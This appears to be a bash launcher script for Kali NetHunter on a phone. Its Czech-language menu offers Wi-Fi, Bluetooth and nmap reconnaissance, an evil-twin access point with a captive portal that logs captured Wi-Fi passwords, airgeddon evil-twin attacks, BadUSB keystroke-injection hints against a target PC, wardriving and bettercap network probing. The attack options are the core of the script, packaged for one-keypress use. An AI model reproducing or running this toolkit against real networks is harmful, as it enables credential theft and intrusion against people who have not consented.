#!/bin/bash
# One-tap NetHunter automation menu. Installed to the Kali chroot as /usr/local/bin/nh-auto
# and auto-launched when the NetHunter Terminal opens the Kali session (hooked in .bashrc).
# Everything an internal-only Poco F1 can do, each a single keypress.
set -uo pipefail
IF_INT=wlan0
pause(){ echo; read -rp "[enter] zpet do menu..." _; }
need(){ command -v "$1" >/dev/null || { echo "chybi $1"; return 1; }; }

scan(){ # passive network scan on internal chip
  echo "[*] skenuji site (interni cip)..."
  wscan "$IF_INT" 2>/dev/null || iw dev "$IF_INT" scan 2>/dev/null | grep -E 'SSID|signal|freq' | head -40
  pause
}

eviltwin_menu(){
  read -rp "cilova SSID (nazev site ke klonovani): " s
  [ -z "$s" ] && return
  read -rp "kanal [6]: " c; c=${c:-6}
  echo "[*] spoustim evil twin '$s' na kanalu $c (Ctrl-C ukonci)"
  echo "[*] zachycena hesla: /tmp/eviltwin/creds.log"
  eviltwin "$s" "$c"
  pause
}

airgeddon_menu(){ need airgeddon && { echo "[*] airgeddon: v menu vyber interface $IF_INT, Evil Twin / Captive Portal"; airgeddon; }; pause; }

recon(){ # scan the network the phone is connected to
  gw=$(ip route 2>/dev/null | awk '/default/{print $3; exit}')
  net=$(echo "$gw" | sed 's/\.[0-9]*$/.0\/24/')
  echo "[*] brana=$gw sit=$net"
  need nmap && nmap -sn "$net" 2>/dev/null | grep -E 'Nmap scan|MAC'
  pause
}

ble(){ need bluetoothctl && { echo "[*] BLE sken 15s..."; (echo "scan on"; sleep 15; echo "scan off"; echo "devices"; echo quit) | bluetoothctl 2>/dev/null | grep -iE 'Device|NEW'; }; pause; }

hid(){ echo "[*] HID/BadUSB: pripoj telefon USB-C do ciloveho PC, pak:"; echo "    /system/bin/hid-keyboard /dev/hidg0 keyboard ..."; echo "  nebo pouzij NetHunter app -> DuckHunter (nahraje DuckyScript)."; pause; }

wardrive(){ need kismet && { echo "[*] kismet (interni cip + GPS). Web na http://localhost:2501"; kismet -c "$IF_INT" 2>/dev/null; }; pause; }

services(){ echo "[*] startuji sshd + bettercap na pozadi"; service ssh start 2>/dev/null; need bettercap && (bettercap -eval "net.probe on" >/tmp/bettercap.log 2>&1 &) ; echo "hotovo"; pause; }

while true; do
  clear
  cat <<'M'
============ NetHunter AUTO (Poco F1) ============
  1) Sken Wi-Fi siti (interni)
  2) Evil twin + captive portal (bypass WPA2/WPA3)
  3) airgeddon (plne menu evil twin)
  4) Recon lokalni site (nmap)
  5) Bluetooth LE sken
  6) HID / BadUSB napoveda
  7) Wardriving (kismet + GPS)
  8) Start sluzeb (ssh + bettercap)
  9) Shell
  0) Konec
=================================================
M
  read -rp "volba: " o || exit 0
  case "$o" in
    1) scan;; 2) eviltwin_menu;; 3) airgeddon_menu;; 4) recon;;
    5) ble;; 6) hid;; 7) wardrive;; 8) services;; 9) bash;; 0) exit 0;;
    *) : ;;
  esac
done
